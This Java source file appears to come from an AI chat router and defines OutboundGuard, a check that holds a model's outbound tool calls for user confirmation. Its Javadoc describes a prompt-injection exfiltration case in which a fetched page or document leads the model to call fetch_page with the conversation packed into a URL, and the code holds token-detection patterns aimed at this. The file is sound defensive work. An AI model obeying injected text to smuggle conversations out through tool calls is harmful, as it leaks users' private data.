/*
 * Copyright (C) 2026 Brian Lantz
 *
 * This program is free software: you can redistribute it and/or modify it under
 * the terms of the GNU General Public License as published by the Free Software
 * Foundation, either version 3 of the License, or (at your option) any later
 * version.
 *
 * This program is distributed in the hope that it will be useful, but WITHOUT ANY
 * WARRANTY; without even the implied warranty of MERCHANTABILITY or FITNESS FOR A
 * PARTICULAR PURPOSE. See the GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License along with
 * this program. If not, see <https://www.gnu.org/licenses/>.
 */
package net.blantz.airouter.utils;

import com.fasterxml.jackson.databind.JsonNode;
import dev.langchain4j.data.message.ChatMessage;
import dev.langchain4j.data.message.Content;
import dev.langchain4j.data.message.TextContent;
import dev.langchain4j.data.message.ToolExecutionResultMessage;
import dev.langchain4j.data.message.UserMessage;
import java.net.URI;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import org.jspecify.annotations.Nullable;

/**
 * Checks the arguments of a model's tool call that sends text off this network (Ai-router#33): a
 * page fetch, a web search, a weather lookup. Ai-router#9 holds tools that change things for the
 * user's "yes" and fences web and document text as data, but these read-only tools run at once, so
 * a page or document that talks the model into {@code fetch_page("https://x/?q=<the
 * conversation>")} would send the conversation out. The check needs no model call:
 *
 * <ul>
 *   <li>{@code fetch_page}: the URL must appear in the conversation as the user, a tool result or a
 *       retrieved document gave it (fragment, trailing slash, scheme and host case aside). A URL
 *       the model composed, with text of its own in it, never does.
 *   <li>{@code web_search}: the query may not carry a URL the conversation didn't give, a run of 24
 *       or more letters and digits with no space (a key, a token, a hash), or more than {@link
 *       #MAX_QUERY} characters.
 *   <li>{@code get_weather_forecast}: no argument longer than {@link #MAX_PLACE} characters.
 * </ul>
 *
 * <p>The conversation is what the session's chat memory holds when the tool runs: the user's
 * messages (with any retrieved documents LangChain4j put in them) and the tool results, never the
 * model's own messages. A call that fails the check is held for the user's confirmation like a
 * write tool, so a legitimate call the check doesn't recognise costs one "yes".
 */
public final class OutboundGuard {

  /** The longest web search query that runs without the user's confirmation. */
  static final int MAX_QUERY = 300;

  /** The longest weather place name that runs without the user's confirmation. */
  static final int MAX_PLACE = 100;

  private static final Pattern URL = Pattern.compile("https?://[^\\s<>\"'`)\\]}|]+");
  private static final Pattern TOKEN = Pattern.compile("[A-Za-z0-9_+/=-]{24,}");
  private static final Pattern LETTER = Pattern.compile("[A-Za-z]");
  private static final Pattern DIGIT = Pattern.compile("\\d");
  private static final String TRAILING = ".,;:!?'\")]}>";

  private OutboundGuard() {}

  /**
   * Why a tool call shouldn't run without the user's confirmation, or null when it may run.
   *
   * @param tool the tool's name
   * @param args its arguments
   * @param conversation the session's messages when it runs; null or empty when unknown
   * @return the reason to hold it, or null
   */
  public static @Nullable String check(
      final String tool, final JsonNode args, final List<ChatMessage> conversation) {
    return switch (tool) {
      case "fetch_page" -> fetch(args.path("url").asText(""), supplied(conversation));
      case "web_search" -> search(args.path("query").asText(""), supplied(conversation));
      case "get_weather_forecast" -> place(args);
      default -> null;
    };
  }

  private static @Nullable String fetch(final String url, final Set<String> supplied) {
    return supplied.contains(normal(url))
        ? null
        : "its URL isn't one you or a tool result gave in this conversation";
  }

  private static @Nullable String search(final String query, final Set<String> supplied) {
    if (query.length() > MAX_QUERY) {
      return "its query is " + query.length() + " characters long";
    }
    final Matcher url = URL.matcher(query);
    while (url.find()) {
      if (!supplied.contains(normal(url.group()))) {
        return "its query carries a URL you didn't give";
      }
    }
    final Matcher token = TOKEN.matcher(URL.matcher(query).replaceAll(" "));
    while (token.find()) {
      if (LETTER.matcher(token.group()).find() && DIGIT.matcher(token.group()).find()) {
        return "its query carries what looks like a key or token";
      }
    }
    return null;
  }

  private static @Nullable String place(final JsonNode args) {
    for (final JsonNode value : args) {
      if (value.asText("").length() > MAX_PLACE) {
        return "its place name is " + value.asText("").length() + " characters long";
      }
    }
    return null;
  }

  /** Every URL the user, a tool result or a retrieved document gave, normalised. */
  static Set<String> supplied(final List<ChatMessage> conversation) {
    final Set<String> urls = new HashSet<>();
    for (final String text : texts(conversation)) {
      final Matcher m = URL.matcher(text);
      while (m.find()) urls.add(normal(m.group()));
    }
    return urls;
  }

  private static List<String> texts(final List<ChatMessage> conversation) {
    final List<String> texts = new ArrayList<>();
    if (conversation == null) return texts;
    for (final ChatMessage message : conversation) {
      if (message instanceof UserMessage user) {
        for (final Content content : user.contents()) {
          if (content instanceof TextContent text) texts.add(text.text());
        }
      } else if (message instanceof ToolExecutionResultMessage result) {
        texts.add(result.text());
      }
    }
    return texts;
  }

  /**
   * A URL as compared: without trailing punctuation, fragment or trailing slash, with scheme and
   * host in lower case and {@code http} as {@code https}.
   *
   * @param raw the URL
   * @return the normalised form; for text that isn't a URL, the text trimmed
   */
  static String normal(final String raw) {
    String url = raw.strip();
    while (!url.isEmpty() && TRAILING.indexOf(url.charAt(url.length() - 1)) >= 0) {
      url = url.substring(0, url.length() - 1);
    }
    final int hash = url.indexOf('#');
    if (hash >= 0) url = url.substring(0, hash);
    try {
      final URI uri = URI.create(url);
      if (uri.getScheme() == null || uri.getRawAuthority() == null) return url;
      String path = uri.getRawPath() == null ? "" : uri.getRawPath();
      if (path.endsWith("/")) path = path.substring(0, path.length() - 1);
      final String query = uri.getRawQuery() == null ? "" : "?" + uri.getRawQuery();
      return "https://" + uri.getRawAuthority().toLowerCase(Locale.ROOT) + path + query;
    } catch (IllegalArgumentException e) {
      return url;
    }
  }
}
